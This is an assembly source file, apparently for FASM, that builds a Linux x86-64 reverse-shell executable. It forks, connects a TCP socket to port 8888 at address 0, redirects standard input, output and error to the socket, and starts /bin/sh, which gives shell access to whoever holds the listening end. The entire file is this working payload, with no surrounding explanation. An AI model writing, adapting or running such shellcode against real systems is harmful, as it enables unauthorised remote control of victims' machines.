format ELF64 executable 



AF_INET equ 2
SOCK_STREAM equ 1
INADDR_ANY equ 0



segment readable executable
start:
    mov rax, 0x39
    syscall ; Fork

    cmp rax, 0
    jnz Quit


    mov rbp, rsp
    sub rsp, 8 + 16 + 8  ; Socket desc + Sockaddr_in + /bin/sh


	mov rax, 0x29
	mov rdi, AF_INET
	mov rsi, SOCK_STREAM
	mov rdx, 0
	syscall ; Socket

	cmp rax, 0
	jl Quit


	mov qword [rbp-8], rax
	mov word [rbp-8-16], AF_INET
	mov dword [rbp-8-16+4], INADDR_ANY
	mov word [rbp-8-16+2], 47138 ; 8888

 
    mov rax, 0x2A
	mov rdi, [rbp-8]
	lea rsi, [rbp-8-16]
	mov rdx, 16
	syscall ; Connect

	cmp rax, 0
	jl Quit



    mov rax, 0x21
    mov rdi, [rbp-8]
    mov rsi, 0
    syscall ; Dup2

    mov rax, 0x21
    inc rsi
    syscall

    mov rax, 0x21
    inc rsi
    syscall



    mov byte [rbp-8-16-8], '/'
    mov byte [rbp-8-16-7], 'b'
    mov byte [rbp-8-16-6], 'i'
    mov byte [rbp-8-16-5], 'n'
    mov byte [rbp-8-16-4], '/'
    mov byte [rbp-8-16-3], 's'
    mov byte [rbp-8-16-2], 'h'
    mov byte [rbp-8-16-1], 0


    lea rcx, [rbp-8-16-8]
    push 0
    push rcx

    mov rax, 0x3B
    mov rdi, rcx
    mov rsi, rsp
    mov rdx, 0
    syscall

Quit:
	mov rax, 0x3C
	xor rdi, rdi
	syscall ; Exit


